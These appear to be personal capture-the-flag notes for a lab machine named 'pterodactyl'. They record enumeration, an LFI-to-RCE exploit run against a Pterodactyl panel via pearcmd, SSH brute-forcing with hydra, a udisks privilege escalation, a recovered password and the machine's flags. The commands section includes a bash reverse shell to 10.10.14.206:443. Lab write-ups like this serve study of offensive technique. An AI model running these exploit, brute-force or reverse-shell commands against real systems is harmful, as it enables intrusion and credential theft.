---
tags:
---
# Enumeration

| Property              | Value |
| --------------------- | ----- |
| IP                    |       |
| OS family             |       |
| Ports                 |       |
| Domain                |       |
| Hostname              |       |
| Web server            |       |
| Web server language   |       |
| Web server frameworks |       |

## Foothold
Initial enumeration
- Interesting services: 22,80
- Cred brute-forcing services: ssh

http
- found subdomain panel.pterodactyl.htb
- found changelog.txt for MonitorLand 1.20.x
- /Public given 403

panel.pterodactyl.htb
- Has RCE for version 1.11.11 -> can get db creds with it, but they don't work for the panel itself -> actually LFI exploit for only PHP files, but we can use a pearcmd.php lfi2rce trick to get RCE
- https://github.com/YoyoChaud/CVE-2025-49132 -> good poc for RCE through PearCMD

Shell as wwwrun
- Ports: 3306, 6379, 25, 9000

Commands
```bash
nmapy $ip
sudo vim /etc/hosts

subdomenum pterodactyl.htb

# https://github.com/YoyoChaud/CVE-2025-49132
python exploit.py http://panel.pterodactyl.htb --rce-cmd whoami --pear-dir /usr/share/php/PEAR
python exploit.py http://panel.pterodactyl.htb --rce-cmd 'bash -i >& /dev/tcp/10.10.14.206/443 0>&1' --pear-dir /usr/share/php/PEAR

mysql -u pterodactyl -h localhost -P 3306 -p  # PteraPanel

hydra -L users.txt -P passwords.txt ssh://$ip  # phileasfogg3 with pass !QAZ2wsx
ssh phileasfogg3@$ip
```

Reverse shell and user flag screenshot

### Screens
nmap
![[Pasted image 20260209174128.png]]

panel.pterodactyl.htb domain found
![[Pasted image 20260209174243.png]]
RCE for pterodactyl to get creds
![[Pasted image 20260209175053.png]]
![[Pasted image 20260209180147.png]]
## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| OS name        |       |
| Kernel version |       |
| Mounts         |       |
| Hostname       |       |
| Webapp home    |       |

Local as phileasfogg3
- ports: 3306, 6379, 25, 9000, 631, 25
	- DB: got user creds but may be able to get more
	- Mail to phileas says `udisksd` has been showing unusual activity -> maybe CVE-2025-8067
- Found udisks exploits for CVE2025-6018 and 6019 as well
- Attack vectors
	- postlog SGID binary? -> seems like nothing

Commands (local)
```bash
whoami

cat /var/spool/mail/phileasfogg3  # Reveals  udisksd vulnerability

# CVE-2025-6019 (after executing the remote commands)
bash exploit.sh  # Choose "C" and we get a root shell
```

Commands (remote)
```bash
# CVE-2025-6018
sspl --cve CVE-2025-6019
python 52386.py -u phileasfogg3 -p '!QAZ2wsx' -i $ip

# CVE-2025-6019
sudo apt install mkfs.xfs
sudo bash exploit.sh  # Press "L" and it will create xfs.image
scp exploit.sh xfs.image phileasfogg3@$ip:/home/phileasfogg3
```

Shell and IP address + root/system flag screenshot

# Exploitation commands
```bash
```

# Flags

| user.txt | d6e3f74f17c4139c2f5160f033ab6316 |
| -------- | -------------------------------- |
| root.txt | fe36c4d148cbe6660fc3d1dc193eac7e |
# Lessons learned
Better tool is needed to search for CVEs and exploit PoCs related to found software, such as pterodactyl and udisksd for this machine

Tool idea: call LLM to generate tldr-like usage summary for a given script

mysql command on target host should be as detailed as possible
